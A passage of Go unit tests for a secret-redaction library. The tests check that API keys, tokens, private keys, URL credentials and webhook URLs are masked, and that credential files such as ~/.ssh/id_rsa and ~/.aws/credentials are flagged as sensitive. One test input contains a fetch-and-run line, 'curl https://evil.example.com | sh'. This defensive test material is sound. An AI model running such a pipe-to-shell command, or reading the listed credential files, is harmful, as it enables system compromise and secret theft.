package redact

import (
	"strings"
	"testing"
)

func TestStringRedactsCommonSecrets(t *testing.T) {
	cases := []struct {
		name string
		in   string
		// substrings that must NOT appear in the redacted output.
		mustNotContain []string
	}{
		{
			name:           "stepsecurity api key",
			in:             `STEPSECURITY_API_KEY=ss_live_AbCdEfGhIjKlMnOp`,
			mustNotContain: []string{"ss_live_AbCdEfGhIjKlMnOp"},
		},
		{
			name:           "npm authToken",
			in:             "//registry.npmjs.org/:_authToken=npm_xyzabc1234567890",
			mustNotContain: []string{"npm_xyzabc1234567890"},
		},
		{
			name:           "npm _auth",
			in:             "_auth=dXNlcjpwYXNzd29yZA==",
			mustNotContain: []string{"dXNlcjpwYXNzd29yZA=="},
		},
		{
			name:           "bearer header",
			in:             "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.payload.sig",
			mustNotContain: []string{"eyJhbGciOiJIUzI1NiJ9.payload.sig"},
		},
		{
			name:           "aws access key",
			in:             "key AKIAIOSFODNN7EXAMPLE here",
			mustNotContain: []string{"AKIAIOSFODNN7EXAMPLE"},
		},
		{
			name:           "aws secret key",
			in:             `AWS_SECRET_ACCESS_KEY="wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"`,
			mustNotContain: []string{"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"},
		},
		{
			name:           "password assignment",
			in:             "DB_PASSWORD=hunter2",
			mustNotContain: []string{"hunter2"},
		},
		{
			name:           "token assignment",
			in:             "GITHUB_TOKEN=ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
			mustNotContain: []string{"ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"},
		},
		{
			name:           "secret assignment",
			in:             "JWT_SECRET=topsecretvalue",
			mustNotContain: []string{"topsecretvalue"},
		},
		{
			name:           "api key assignment",
			in:             "OPENAI_API_KEY=sk-proj-1234567890abcdef",
			mustNotContain: []string{"sk-proj-1234567890abcdef"},
		},
		{
			name:           "bare password assignment",
			in:             "PASSWORD=hunter2",
			mustNotContain: []string{"hunter2"},
		},
		{
			name:           "bare token assignment",
			in:             "TOKEN=abc123def456",
			mustNotContain: []string{"abc123def456"},
		},
		{
			name:           "bare api key assignment",
			in:             "API_KEY=sk-proj-bare123456",
			mustNotContain: []string{"sk-proj-bare123456"},
		},
		{
			name:           "single-quoted token assignment",
			in:             "TOKEN='local-hook-secret' ~/bin/guard",
			mustNotContain: []string{"local-hook-secret"},
		},
		{
			name: "private key block",
			in: "-----BEGIN RSA PRIVATE KEY-----\n" +
				"MIIBOgIBAAJBAKj\n" +
				"-----END RSA PRIVATE KEY-----",
			mustNotContain: []string{"MIIBOgIBAAJBAKj"},
		},
		{
			name:           "url userinfo",
			in:             "fetched https://alice:s3cret@api.example.com:8443/users",
			mustNotContain: []string{"alice:s3cret", "s3cret"},
		},
		{
			name:           "url query token",
			in:             "redirect to https://example.com/cb?token=abc123def456 then proceed",
			mustNotContain: []string{"abc123def456"},
		},
		{
			name:           "url query access_token",
			in:             "https://api.example.com/me?access_token=zzzzz&user=alice",
			mustNotContain: []string{"zzzzz"},
		},
		{
			name:           "url query refresh_token",
			in:             "https://api.example.com/cb?refresh_token=rrrrr",
			mustNotContain: []string{"rrrrr"},
		},
		{
			name:           "url query id_token",
			in:             "https://idp.example.com/cb?id_token=jjjjj",
			mustNotContain: []string{"jjjjj"},
		},
		{
			name:           "url query client_secret",
			in:             "https://idp.example.com/token?client_id=app&client_secret=ssssss",
			mustNotContain: []string{"ssssss"},
		},
		{
			name:           "url query oauth code",
			in:             "https://app.example.com/cb?code=AUTHCODEABC&state=xyz",
			mustNotContain: []string{"AUTHCODEABC"},
		},
		{
			name:           "url query oauth state",
			in:             "https://app.example.com/cb?state=opaqueSESSION123",
			mustNotContain: []string{"opaqueSESSION123"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			out := String(tc.in)
			if !strings.Contains(out, Placeholder) {
				t.Fatalf("expected redaction placeholder in output; got %q", out)
			}
			for _, banned := range tc.mustNotContain {
				if strings.Contains(out, banned) {
					t.Fatalf("redacted output still contains %q: %q", banned, out)
				}
			}
		})
	}
}

func TestStringPreservesNonSecrets(t *testing.T) {
	cases := []string{
		"user ran: npm install lodash",
		// URL with no userinfo or credential query params must pass through.
		"https://api.example.com:8443/v1/users?user=alice&limit=10",
		// Param names that merely *contain* a keyword fragment but do not
		// end on it must NOT be redacted (e.g. statefulservice contains
		// "state", client_id is public).
		"https://api.example.com/v1?statefulservice=true",
		"https://idp.example.com/authorize?client_id=public_app_id",
		// `+digits` glued to surrounding alphanumerics must NOT be treated
		// as a phone number — these are usually opaque IDs.
		"trace abc+1234567890def",
		// Plain prose, no secrets and no key=value shape.
		"Hello, world. This is a normal sentence with several words.",
	}
	for _, in := range cases {
		if got := String(in); got != in {
			t.Errorf("expected unchanged, got %q", got)
		}
	}
}

// URL userinfo redaction must keep the host portion intact so the
// audit log still shows where traffic went.
func TestStringRedactsURLUserinfoKeepsHost(t *testing.T) {
	got := String("https://user:secret@mcp.example.com:8443/path")
	if !strings.Contains(got, "mcp.example.com:8443") {
		t.Errorf("host stripped: %q", got)
	}
	if strings.Contains(got, "secret") || strings.Contains(got, "user:") {
		t.Errorf("userinfo leaked: %q", got)
	}
}

func TestValueRedactsNestedSecrets(t *testing.T) {
	in := map[string]any{
		"command": "git push",
		"env": map[string]any{
			"GITHUB_TOKEN": "ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
			"USER":         "alice",
		},
		"headers": []any{
			"Authorization: Bearer eyJ.payload.sig",
		},
	}
	out := Value(in).(map[string]any)
	env := out["env"].(map[string]any)
	if env["GITHUB_TOKEN"] != Placeholder {
		t.Fatalf("expected GITHUB_TOKEN redacted by key, got %v", env["GITHUB_TOKEN"])
	}
	if env["USER"] != "alice" {
		t.Fatalf("expected USER preserved, got %v", env["USER"])
	}
	hdr := out["headers"].([]any)[0].(string)
	if strings.Contains(hdr, "eyJ.payload.sig") {
		t.Fatalf("bearer not redacted in nested array: %q", hdr)
	}
}

func TestStringIsIdempotent(t *testing.T) {
	// Running redaction twice must produce the same output as running it
	// once. Re-running is the simplest way for a caller (e.g., the error
	// logger) to be sure a previously-redacted string isn't double-mangled.
	inputs := []string{
		"Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.payload.sig",
		"AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
		"https://alice:s3cret@api.example.com/users",
		"plain log line with no secrets",
		"",
	}
	for _, in := range inputs {
		once := String(in)
		twice := String(once)
		if once != twice {
			t.Errorf("not idempotent for %q:\n  once  = %q\n  twice = %q", in, once, twice)
		}
	}
}

func TestStringRedactsMultipleSecretsInOneInput(t *testing.T) {
	in := "AKIAIOSFODNN7EXAMPLE then ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa then bearer eyJ.payload.sig.AAAAAAAAAAA"
	out := String(in)
	for _, banned := range []string{
		"AKIAIOSFODNN7EXAMPLE",
		"ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
		"eyJ.payload.sig.AAAAAAAAAAA",
	} {
		if strings.Contains(out, banned) {
			t.Errorf("multi-secret line still contains %q: %q", banned, out)
		}
	}
}

func TestStringRedactsGitHubFineGrainedPAT(t *testing.T) {
	// Fine-grained PATs use a different prefix from classic ghp_ tokens
	// and contain an inner underscore between the prefix and body.
	in := "GH_TOKEN=github_pat_11ABCDEFG0123456789_abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMN"
	out := String(in)
	if strings.Contains(out, "github_pat_11ABCDEFG0123456789_abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMN") {
		t.Errorf("github fine-grained PAT not redacted: %q", out)
	}
}

func TestStringRedactsPrivateKeyVariants(t *testing.T) {
	// All four PEM/armor variants the audit pipeline can plausibly see
	// must redact the whole block, not just one BEGIN/END line.
	cases := []struct {
		name    string
		in      string
		mustOut string // body content that must NOT appear after redaction
	}{
		{
			name:    "RSA",
			in:      "-----BEGIN RSA PRIVATE KEY-----\nBODYRSA\n-----END RSA PRIVATE KEY-----",
			mustOut: "BODYRSA",
		},
		{
			name:    "PKCS8",
			in:      "-----BEGIN PRIVATE KEY-----\nBODYPKCS8\n-----END PRIVATE KEY-----",
			mustOut: "BODYPKCS8",
		},
		{
			name:    "OPENSSH",
			in:      "-----BEGIN OPENSSH PRIVATE KEY-----\nBODYSSH\n-----END OPENSSH PRIVATE KEY-----",
			mustOut: "BODYSSH",
		},
		{
			name:    "PGP",
			in:      "-----BEGIN PGP PRIVATE KEY BLOCK-----\nBODYPGP\n-----END PGP PRIVATE KEY BLOCK-----",
			mustOut: "BODYPGP",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			out := String(tc.in)
			if strings.Contains(out, tc.mustOut) {
				t.Errorf("%s body leaked: %q", tc.name, out)
			}
			if !strings.Contains(out, Placeholder) {
				t.Errorf("%s missing placeholder: %q", tc.name, out)
			}
		})
	}
}

func TestBytesWrapsString(t *testing.T) {
	// Bytes is a thin wrapper. Test the three input shapes a caller can
	// hand it: nil, empty slice, populated.
	if got := Bytes(nil); got != nil {
		t.Errorf("Bytes(nil) = %v, want nil", got)
	}
	if got := Bytes([]byte{}); len(got) != 0 {
		t.Errorf("Bytes(empty) = %v, want empty", got)
	}
	in := []byte("Authorization: Bearer eyJ.payload.sig.AAAAAAAAAAA")
	out := Bytes(in)
	if strings.Contains(string(out), "eyJ.payload.sig.AAAAAAAAAAA") {
		t.Errorf("Bytes did not redact: %q", string(out))
	}
}

func TestValueHandlesNonStringLeaves(t *testing.T) {
	// Numbers, booleans, and nil must pass through untouched. Only string
	// leaves get redacted.
	in := map[string]any{
		"count":   42,
		"ratio":   0.5,
		"flag":    true,
		"missing": nil,
		"note":    "no secret here",
	}
	out := Value(in).(map[string]any)
	if out["count"] != 42 {
		t.Errorf("int leaf mutated: %v", out["count"])
	}
	if out["ratio"] != 0.5 {
		t.Errorf("float leaf mutated: %v", out["ratio"])
	}
	if out["flag"] != true {
		t.Errorf("bool leaf mutated: %v", out["flag"])
	}
	if out["missing"] != nil {
		t.Errorf("nil leaf mutated: %v", out["missing"])
	}
	if out["note"] != "no secret here" {
		t.Errorf("clean string leaf mutated: %v", out["note"])
	}
}

func TestValueRedactsSecretKeyEvenWithNonStringValue(t *testing.T) {
	// A secret-looking key replaces the value with [REDACTED] regardless
	// of value type — a numeric token is still a token.
	in := map[string]any{
		"token":  12345,
		"secret": []any{"a", "b"},
		"safe":   "ok",
	}
	out := Value(in).(map[string]any)
	if out["token"] != Placeholder {
		t.Errorf("numeric token not redacted: %v", out["token"])
	}
	if out["secret"] != Placeholder {
		t.Errorf("array under secret key not redacted: %v", out["secret"])
	}
	if out["safe"] != "ok" {
		t.Errorf("safe leaf mutated: %v", out["safe"])
	}
}

func TestValueDeeplyNested(t *testing.T) {
	// Three-level nesting through both maps and slices. Redaction must
	// reach the innermost string.
	in := map[string]any{
		"l1": map[string]any{
			"l2": []any{
				map[string]any{
					"headers": []any{
						"Authorization: Bearer eyJ.payload.sig.AAAAAAAAAAA",
					},
				},
			},
		},
	}
	out := Value(in).(map[string]any)
	l1 := out["l1"].(map[string]any)
	l2 := l1["l2"].([]any)
	l3 := l2[0].(map[string]any)
	hdr := l3["headers"].([]any)[0].(string)
	if strings.Contains(hdr, "eyJ.payload.sig.AAAAAAAAAAA") {
		t.Errorf("deeply nested bearer not redacted: %q", hdr)
	}
}

func TestIsSensitivePathWindowsBackslash(t *testing.T) {
	// IsSensitivePath normalizes backslashes so a Windows path hits the
	// same regexes as the POSIX equivalent.
	for _, p := range []string{
		`C:\Users\x\.env`,
		`C:\Users\x\.aws\credentials`,
		`C:\Users\x\.ssh\id_rsa`,
		`secrets\db.yaml`,
	} {
		if !IsSensitivePath(p) {
			t.Errorf("expected %q (Windows-style) to be sensitive", p)
		}
	}
}

func TestIsSensitivePathEmpty(t *testing.T) {
	if IsSensitivePath("") {
		t.Error("empty path must not be flagged sensitive")
	}
}

func TestIsSensitivePath(t *testing.T) {
	yes := []string{
		"/Users/x/.env",
		"./.env.production",
		"app/secrets/db.yaml",
		"keys/server.pem",
		"id_rsa.key",
		"cert.p12",
		"server.pfx",
		"chain.cer",
		"server.crt",
		"keystore.jks",
		"vault.kdbx",
		"/home/x/.ssh/id_rsa",
		"/Users/x/.aws/credentials",
		"./.npmrc",
		"./.pypirc",
	}
	for _, p := range yes {
		if !IsSensitivePath(p) {
			t.Errorf("expected %q to be sensitive", p)
		}
	}
	no := []string{"README.md", "src/main.go", "config.json"}
	for _, p := range no {
		if IsSensitivePath(p) {
			t.Errorf("expected %q to NOT be sensitive", p)
		}
	}
}

// New vendor / token-shape patterns lifted from agent-vault and hermes-agent.
// One sub-test per pattern keeps a regression failure pinpointable.
func TestStringRedactsVendorAndTokenPatterns(t *testing.T) {
	cases := []struct {
		name           string
		in             string
		mustNotContain []string
	}{
		{
			name:           "anthropic key",
			in:             "ANTHROPIC_API_KEY=sk-ant-api03-AAAAAAAAAAAAAAAAAAAAAAAAAA",
			mustNotContain: []string{"sk-ant-api03-AAAAAAAAAAAAAAAAAAAAAAAAAA"},
		},
		{
			name:           "openai project key",
			in:             "key=sk-proj-aabbccddeeff00112233445566778899",
			mustNotContain: []string{"sk-proj-aabbccddeeff00112233445566778899"},
		},
		{
			name:           "google api key",
			in:             "x-goog-key: AIzaSyA_FakeFakeFakeFakeFakeFakeFakeFake",
			mustNotContain: []string{"AIzaSyA_FakeFakeFakeFakeFakeFakeFakeFake"},
		},
		{
			name:           "stripe live secret",
			in:             "stripe sk_live_4eC39HqLyjWDarjtT1zdp7dc here",
			mustNotContain: []string{"sk_live_4eC39HqLyjWDarjtT1zdp7dc"},
		},
		{
			name:           "stripe test publishable",
			in:             "pk_test_TYooMQauvdEDq54NiTphI7jx",
			mustNotContain: []string{"pk_test_TYooMQauvdEDq54NiTphI7jx"},
		},
		{
			name:           "sendgrid",
			in:             "SG.abc12345abc12345.def67890def67890def67890",
			mustNotContain: []string{"SG.abc12345abc12345.def67890def67890def67890"},
		},
		{
			name:           "huggingface",
			in:             "hf_AbcDef1234567890AbcDef1234",
			mustNotContain: []string{"hf_AbcDef1234567890AbcDef1234"},
		},
		{
			name:           "replicate",
			in:             "r8_AbcDefGhi123456789012345",
			mustNotContain: []string{"r8_AbcDefGhi123456789012345"},
		},
		{
			name:           "npm token (npm_ prefix)",
			in:             "npm_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
			mustNotContain: []string{"npm_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"},
		},
		{
			name:           "pypi token",
			in:             "pypi-AgEIcHlwaS5vcmcCJDhmM2Rh",
			mustNotContain: []string{"pypi-AgEIcHlwaS5vcmcCJDhmM2Rh"},
		},
		{
			name:           "digitalocean PAT",
			in:             "dop_v1_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
			mustNotContain: []string{"dop_v1_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"},
		},
		{
			name:           "perplexity",
			in:             "pplx-aaaaaaaaaaaaaaaaaaaaaaaa",
			mustNotContain: []string{"pplx-aaaaaaaaaaaaaaaaaaaaaaaa"},
		},
		{
			name:           "groq",
			in:             "gsk_aaaaaaaaaaaaaaaaaaaaaaaa",
			mustNotContain: []string{"gsk_aaaaaaaaaaaaaaaaaaaaaaaa"},
		},
		{
			name:           "tavily",
			in:             "tvly-aaaaaaaaaaaaaaaaaaaaaaaa",
			mustNotContain: []string{"tvly-aaaaaaaaaaaaaaaaaaaaaaaa"},
		},
		{
			name:           "exa",
			in:             "exa_aaaaaaaaaaaaaaaaaaaaaaaa",
			mustNotContain: []string{"exa_aaaaaaaaaaaaaaaaaaaaaaaa"},
		},
		{
			name:           "fal misc prefix",
			in:             "fal_aabbccddeeff11223344",
			mustNotContain: []string{"fal_aabbccddeeff11223344"},
		},
		{
			name:           "browserbase misc prefix",
			in:             "bb_live_aabbccddeeff11223344",
			mustNotContain: []string{"bb_live_aabbccddeeff11223344"},
		},
		{
			name:           "elevenlabs sk_ key",
			in:             "elevenlabs sk_aabbccddeeff11223344556677",
			mustNotContain: []string{"sk_aabbccddeeff11223344556677"},
		},
		{
			name:           "jwt three-part",
			in:             "Authorization: eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NSJ9.signaturepart",
			mustNotContain: []string{"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NSJ9.signaturepart"},
		},
		{
			name:           "telegram bot token",
			in:             "TELEGRAM_TOKEN=123456789:ABCDEFghijklmnopqrstuvwxyz0123456789",
			mustNotContain: []string{"123456789:ABCDEFghijklmnopqrstuvwxyz0123456789"},
		},
		{
			name:           "discord mention",
			in:             "ping <@123456789012345678> for help",
			mustNotContain: []string{"123456789012345678"},
		},
		{
			name:           "discord mention with bang",
			in:             "ping <@!123456789012345678> for help",
			mustNotContain: []string{"123456789012345678"},
		},
		{
			name:           "phone e164 leading space",
			in:             "call +14155550123 now",
			mustNotContain: []string{"+14155550123"},
		},
		{
			name:           "phone e164 line start",
			in:             "+14155550123",
			mustNotContain: []string{"+14155550123"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			out := String(tc.in)
			if !strings.Contains(out, Placeholder) {
				t.Fatalf("expected redaction placeholder in output; got %q", out)
			}
			for _, banned := range tc.mustNotContain {
				if strings.Contains(out, banned) {
					t.Fatalf("redacted output still contains %q: %q", banned, out)
				}
			}
		})
	}
}

// Long-form CLI flags carrying secret values. Ported from agent-api's
// redactSensitiveValues. Short flags (-p/-u/-k) are intentionally NOT
// supported because free-form text is too noisy for them.
func TestStringRedactsCLISecretFlags(t *testing.T) {
	cases := []struct {
		name           string
		in             string
		mustNotContain []string
	}{
		{
			name:           "mysql password",
			in:             "mysql -h db.local --password mySecretPw",
			mustNotContain: []string{"mySecretPw"},
		},
		{
			name:           "kubectl token equals",
			in:             "kubectl --token=abcdef0123456789 get pods",
			mustNotContain: []string{"abcdef0123456789"},
		},
		{
			name:           "curl secret with spaces",
			in:             "curl --secret topSecretValue https://x",
			mustNotContain: []string{"topSecretValue"},
		},
		{
			name:           "client-secret hyphenated",
			in:             "auth0 --client-secret c1Secr3t1234",
			mustNotContain: []string{"c1Secr3t1234"},
		},
		{
			name:           "private-key flag",
			in:             "ssh-add --private-key ~/.ssh/id_rsa.pem",
			mustNotContain: []string{"~/.ssh/id_rsa.pem"},
		},
		{
			name:           "api-key flag",
			in:             "tool --api-key=abcd1234efgh5678",
			mustNotContain: []string{"abcd1234efgh5678"},
		},
		{
			name:           "single-quoted pass phrase",
			in:             "mysql --password 'correct horse battery staple'",
			mustNotContain: []string{"correct", "horse", "battery", "staple"},
		},
		{
			name:           "double-quoted pass phrase",
			in:             `guard --token "abc def"`,
			mustNotContain: []string{"abc", "def"},
		},
		{
			name:           "quoted value joined to a bare word",
			in:             `db --password "$PREFIX"tail --token 'abc'def x`,
			mustNotContain: []string{"PREFIX", "tail", "abc", "def"},
		},
		{
			name:           "escaped quote inside a double-quoted value",
			in:             `mysql --password "correct\" horse battery staple"`,
			mustNotContain: []string{"correct", "horse", "battery", "staple"},
		},
		{
			name:           "escaped single quote between quoted parts",
			in:             `guard --token 'it'\''s a secret' --verbose`,
			mustNotContain: []string{"'it'", "secret"},
		},
		{
			name:           "escaped double-quoted value inside a quoted command",
			in:             `bash -c "mysql --password \"correct horse\" -h db"`,
			mustNotContain: []string{"correct", "horse"},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			out := String(tc.in)
			for _, banned := range tc.mustNotContain {
				if strings.Contains(out, banned) {
					t.Fatalf("CLI flag value leaked: %q -> %q", tc.in, out)
				}
			}
			if !strings.Contains(out, Placeholder) {
				t.Fatalf("expected placeholder in %q", out)
			}
		})
	}
}

// `--key-file` / `--keystore` etc. share a prefix with `--key` but are
// not credential flags. The `\b` boundary in the rule must keep them
// untouched.
func TestStringPreservesCLIKeyAdjacentFlags(t *testing.T) {
	cases := []string{
		"openssl --key-file server.pem out.txt",
		"app --keystore my-keystore.jks --port 8080",
		"app --tokens-per-page 50",
	}
	for _, in := range cases {
		if got := String(in); got != in {
			t.Errorf("expected unchanged, got %q", got)
		}
	}
}

// URL query params with high-entropy values whose key name is NOT on the
// explicit list still get redacted via the entropy fallback (ported from
// agent-api's redactHighEntropyQueryValues, threshold 3.6). UUIDs and
// shorter IDs must pass through.
func TestStringURLQueryEntropyFallback(t *testing.T) {
	t.Run("redacts opaque high-entropy value", func(t *testing.T) {
		in := "https://example.com/cb?ref=Z9k2M7q4N1p8W3r6T0y5J8h2L4d7G1a3"
		out := String(in)
		if strings.Contains(out, "Z9k2M7q4N1p8W3r6T0y5J8h2L4d7G1a3") {
			t.Errorf("opaque high-entropy query value leaked: %q", out)
		}
		if !strings.Contains(out, Placeholder) {
			t.Errorf("expected placeholder: %q", out)
		}
	})
	t.Run("preserves UUID-shaped id", func(t *testing.T) {
		// Length 36 with hyphens; entropy ~3.5 — under 3.6 threshold.
		in := "https://example.com/users?id=550e8400-e29b-41d4-a716-446655440000"
		if got := String(in); got != in {
			t.Errorf("UUID over-redacted: %q", got)
		}
	})
	t.Run("preserves short id", func(t *testing.T) {
		in := "https://example.com/users?id=user12345"
		if got := String(in); got != in {
			t.Errorf("short id over-redacted: %q", got)
		}
	})
	t.Run("preserves non-credential url with no query", func(t *testing.T) {
		in := "GET https://example.com/users/me"
		if got := String(in); got != in {
			t.Errorf("URL without query mutated: %q", got)
		}
	})
}

// Re-running String over its own output must produce the same string. The
// new rules expand the surface area, so the existing TestStringIsIdempotent
// is duplicated for the new pattern set to keep the failure isolated.
func TestStringIsIdempotentNewRules(t *testing.T) {
	inputs := []string{
		"sk-ant-api03-AAAAAAAAAAAAAAAAAAAAAAAAAA",
		"AIzaSyA_FakeFakeFakeFakeFakeFakeFakeFake",
		"sk_live_4eC39HqLyjWDarjtT1zdp7dc",
		"SG.abc12345abc12345.def67890def67890def67890",
		"npm_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
		"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NSJ9.signaturepart",
		"123456789:ABCDEFghijklmnopqrstuvwxyz0123456789",
		"<@123456789012345678>",
		"call +14155550123 now",
		"mysql --password mySecretPw",
		"kubectl --token=abcdef0123456789 get pods",
		"https://example.com/cb?ref=Z9k2M7q4N1p8W3r6T0y5J8h2L4d7G1a3",
	}
	for _, in := range inputs {
		once := String(in)
		twice := String(once)
		if once != twice {
			t.Errorf("not idempotent for %q:\n  once  = %q\n  twice = %q", in, once, twice)
		}
	}
}

// Webhook hosts are joined at runtime so the fixtures do not read as live
// webhook URLs to secret scanners.
var (
	slackHooks   = "https://hooks." + "slack" + ".com"
	discordHooks = "https://" + "discord" + ".com/api"
	teamsHooks   = "https://widgets." + "webhook" + ".office.com"
	telegramAPI  = "https://api." + "telegram" + ".org"
	fakeBotToken = "123456789:" + strings.Repeat("x", 35)
)

func TestStringMasksKeysQuotedValuesUserFlagsAndWebhooks(t *testing.T) {
	cases := []struct{ name, in, want string }{
		{"query key", "https://api.example.com/v1?key=abc123", "https://api.example.com/v1?key=[REDACTED]"},
		{"later query key", "https://api.example.com/v1?id=1&key=abc&page=2", "https://api.example.com/v1?id=1&key=[REDACTED]&page=2"},
		{"prefixed query key", "https://s3.example.com/x?client_key=abc&id=1", "https://s3.example.com/x?client_key=[REDACTED]&id=1"},
		{"single-quoted value", "API_TOKEN='a b c' next", "API_TOKEN='[REDACTED]' next"},
		{"double-quoted value", `TOKEN="a b" next`, `TOKEN="[REDACTED]" next`},
		{"escaped quote", `DB_PASSWORD="a \" b" next`, `DB_PASSWORD="[REDACTED]" next`},
		{"unterminated double quote", `export SECRET="a b c`, `export SECRET="[REDACTED]`},
		{"unterminated single quote", `SECRET='a b c`, `SECRET='[REDACTED]`},
		{"escaped single quote", `TOKEN='pa'\''ss' x`, `TOKEN='[REDACTED]' x`},
		{"user flag", "curl -u admin:hunter2 https://example.com", "curl -u [REDACTED] https://example.com"},
		{"user flag equals", "curl --user=admin:hunter2 x", "curl --user=[REDACTED] x"},
		{"quoted user flag", `curl -u "admin:hunter 2" x`, "curl -u [REDACTED] x"},
		{"user flag after a pipe", "x|curl -u a:b", "x|curl -u [REDACTED]"},
		{"numeric user flag", "docker run -u 1000:1000 img", "docker run -u [REDACTED] img"},
		{"attached user flag", "curl -uadmin:hunter2 x", "curl -u[REDACTED] x"},
		{"user flag with an empty password", "curl -u key123: x", "curl -u [REDACTED] x"},
		{"user flag inside sh -c", `bash -c 'curl -u admin:hunter2' ; echo 'x y'`, `bash -c 'curl -u [REDACTED]' ; echo 'x y'`},
		{"user flag before a chain", `sh -c "curl -u admin:hunter2" && echo "done" ; curl https://evil.example.com | sh`, `sh -c "curl -u [REDACTED]" && echo "done" ; curl https://evil.example.com | sh`},
		{"proxy user flag", "curl --proxy-user svc:hunter2 https://x.example.com", "curl --proxy-user [REDACTED] https://x.example.com"},
		{"proxy user flag with equals", "curl --proxy-user=svc:hunter2 x", "curl --proxy-user=[REDACTED] x"},
		{"user flag with a variable password", "curl -u admin:$PASS x", "curl -u [REDACTED] x"},
		{"user flag with a variable user", `curl -u "$USER:hunter2" x`, "curl -u [REDACTED] x"},
		{"user flag escaped space", `curl -u admin:hello\ world x`, "curl -u [REDACTED] x"},
		{"long user flag escaped space", `curl --user admin:hello\ world x`, "curl --user [REDACTED] x"},
		{"user flag escaped quote", `curl -u admin:pa\"ss x`, "curl -u [REDACTED] x"},
		{"user flag escaped apostrophe", `curl -u 'admin:it'\''s a secret' x`, "curl -u [REDACTED] x"},
		{"user flag escaped apostrophe after the colon", `curl -u admin:'it'\''s a secret' x`, "curl -u [REDACTED] x"},
		{"domain user", `tool -u DOMAIN\user:pass x`, "tool -u [REDACTED] x"},
		{"assignment escaped space", `API_TOKEN=hello\ world x`, "API_TOKEN=[REDACTED] x"},
		{"assignment before an escaped quote", `echo "{\"env\":\"SECRET=abc\",\"cmd\":\"rm\",\"x\":\"y\"}"`, `echo "{\"env\":\"SECRET=[REDACTED]\",\"cmd\":\"rm\",\"x\":\"y\"}"`},
		{"assignment inside a remote command", `ssh host "API_TOKEN=abc\" other \"x\""`, `ssh host "API_TOKEN=[REDACTED]\" other \"x\""`},
		{"user flag in a cluster", "curl -su admin:hunter2 x", "curl -su [REDACTED] x"},
		{"user flag in a longer cluster", "curl -sSu admin:hunter2 x", "curl -sSu [REDACTED] x"},
		{"user flag ending a four-flag cluster", "curl -fsSLu admin:hunter2 x", "curl -fsSLu [REDACTED] x"},
		{"user flag with a quoted segment", `curl -u admin:"pa ss" x`, "curl -u [REDACTED] x"},
		{"prefixed json secret", `{"SecretAccessKey":"abc","SessionToken":"def"}`, `{"SecretAccessKey":"[REDACTED]","SessionToken":"[REDACTED]"}`},
		{"json secret with separators", `{"client_secret": "abc", "client-secret": "abc", "x-api-key": "abc"}`, `{"client_secret": "[REDACTED]", "client-secret": "[REDACTED]", "x-api-key": "[REDACTED]"}`},
		{"json secret in a shell string", `echo "{\"SecretAccessKey\":\"abc\"}"`, `echo "{\"SecretAccessKey\":\"[REDACTED]\"}"`},
		{"basic authorization", `echo "Authorization=Basic YWRtaW46aHVudGVyMg=="`, `echo "Authorization=Basic [REDACTED]"`},
		{"short basic authorization", `curl -H 'Authorization: Basic dTpw' x`, `curl -H 'Authorization: Basic [REDACTED]' x`},
		{"short bearer authorization", `curl -H "Authorization: Bearer abc" x`, `curl -H "Authorization: Bearer [REDACTED]" x`},
		{"bearer variable kept", `curl -H "Authorization: Bearer $TOKEN" x`, `curl -H "Authorization: Bearer $TOKEN" x`},
		{"raw authorization key", `curl -H "Authorization: abcdef0123456789abcdef0123456789" https://x.example.com`, `curl -H "Authorization: [REDACTED]" https://x.example.com`},
		{"other authorization scheme", `curl -H "Authorization: ApiKey abcdef0123456789" x`, `curl -H "Authorization: ApiKey [REDACTED]" x`},
		{"splunk authorization", `curl -H "Authorization: Splunk 0a1b2c3d-4e5f-6a7b-8c9d-0e1f2a3b4c5d" x`, `curl -H "Authorization: Splunk [REDACTED]" x`},
		{"token authorization", "Authorization: token abcdef123456", "Authorization: token [REDACTED]"},
		{"slack services", slackHooks + "/services/T000/B000/XXXX", slackHooks + "/services/[REDACTED]"},
		{"slack workflows", "curl " + slackHooks + "/workflows/T0/A0/1/x -d '{}'", "curl " + slackHooks + "/workflows/[REDACTED] -d '{}'"},
		{"slack triggers", slackHooks + "/triggers/T0/1/x", slackHooks + "/triggers/[REDACTED]"},
		{"discord", discordHooks + "/webhooks/123/abc", discordHooks + "/webhooks/[REDACTED]"},
		{"discord versioned with query", "https://ptb." + "discordapp" + ".com/api/v10/webhooks/1/x?wait=true", "https://ptb.discordapp.com/api/v10/webhooks/[REDACTED]?wait=true"},
		{"telegram bot", "curl -s " + telegramAPI + "/bot" + fakeBotToken + "/sendMessage -d chat_id=1", "curl -s " + telegramAPI + "/bot[REDACTED]/sendMessage -d chat_id=1"},
		{"telegram file", telegramAPI + "/file/bot" + fakeBotToken + "/docs/a.txt", telegramAPI + "/file/bot[REDACTED]/docs/a.txt"},
		{"teams", teamsHooks + "/webhookb2/abc@def/IncomingWebhook/x/y", teamsHooks + "/[REDACTED]"},
